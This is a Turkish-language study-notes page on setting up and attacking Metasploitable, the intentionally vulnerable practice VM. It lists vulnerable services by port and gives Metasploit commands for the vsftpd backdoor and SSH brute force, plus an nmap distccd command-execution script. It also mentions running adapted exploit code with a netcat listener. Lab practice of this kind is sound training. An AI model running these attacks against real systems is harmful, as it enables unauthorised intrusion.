---
baslik: "Metasploitable"
etiketler: [metasploitable, sanal-makine, lab, ctf]
kategori: varlik
olusturulma: 2026-04-10
guncelleme: 2026-04-10
kaynak_sayisi: 5
ilgili_kaynaklar: [73 Metasploitable Yüklemesi.txt, 81 Meterpreter.txt, 85 Session Açmak.txt, 86 SMTP.txt, 88 VNC.txt]
---

# Metasploitable

Metasploitable, Rapid7 tarafından geliştirilen, **kasıtlı olarak zafiyetli bırakılmış** bir Linux sanal makine görüntüsüdür. Sızma testi becerilerini güvenli bir ortamda pratik etmek için kullanılır.

## Kurulum

1. VMDK dosyasını indir
2. [[virtualbox]]'ta yeni makine oluştur: Linux / Ubuntu 64-bit
3. RAM: 512 MB – 1 GB yeterli
4. "Var olan sabit disk kullan" seçip VMDK dosyasını göster
5. Ağ ayarı: **NAT Network** (Kali ile aynı ağda)
6. Promiscuous Mode: "Tümüne İzin Ver"

### Varsayılan Giriş Bilgileri
- **Kullanıcı:** `msfadmin`
- **Parola:** `msfadmin`

## Açık Portlar ve Servisler

Metasploitable'da onlarca açık port ve zafiyet barındırır:

| Port | Servis | Zafiyet |
|------|--------|---------|
| 21 | FTP (vsFTPd 2.3.4) | Arka kapı zafiyeti |
| 22 | SSH | Brute-force ile kırılabilir |
| 25 | SMTP | Kullanıcı enumerasyonu |
| 80 | HTTP | Web uygulama zafiyetleri |
| 139/445 | Samba | Uzaktan kod çalıştırma |
| 3306 | MySQL | Varsayılan parola |
| 3632 | distccd | Uzaktan komut çalıştırma |
| 5432 | PostgreSQL | Varsayılan parola + RCE |
| 5900 | VNC | Brute-force ile kırılabilir |

## Hackleme Yöntemleri

### Exploit Kullanarak (MSF Console)
```
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS <ip>
exploit
```

### Brute Force ile (SSH/VNC)
```
use auxiliary/scanner/ssh/ssh_login
set RHOSTS <ip>
set USERNAME msfadmin
set PASS_FILE /path/to/passwords.txt
exploit
```

### NSE Script ile (distccd)
```bash
nmap --script distccd-cve2004-2687 \
     --script-args distccd-cve2004-2687.cmd=id \
     -p 3632 <ip>
```

### Manuel Exploit (Python)
GitHub'dan exploit kodu bulunup, düzenlenerek (Python 2→3 çevirisi, payload oluşturma) çalıştırılabilir. [[netcat]] ile bağlantı dinlenir.

## İlgili Sayfalar

- [[metasploit]]
- [[meterpreter]]
- [[nmap]]
- [[nse]]
- [[kaba-kuvvet-saldirisi]]
- [[virtualbox]]
- [[sanal-makine]]
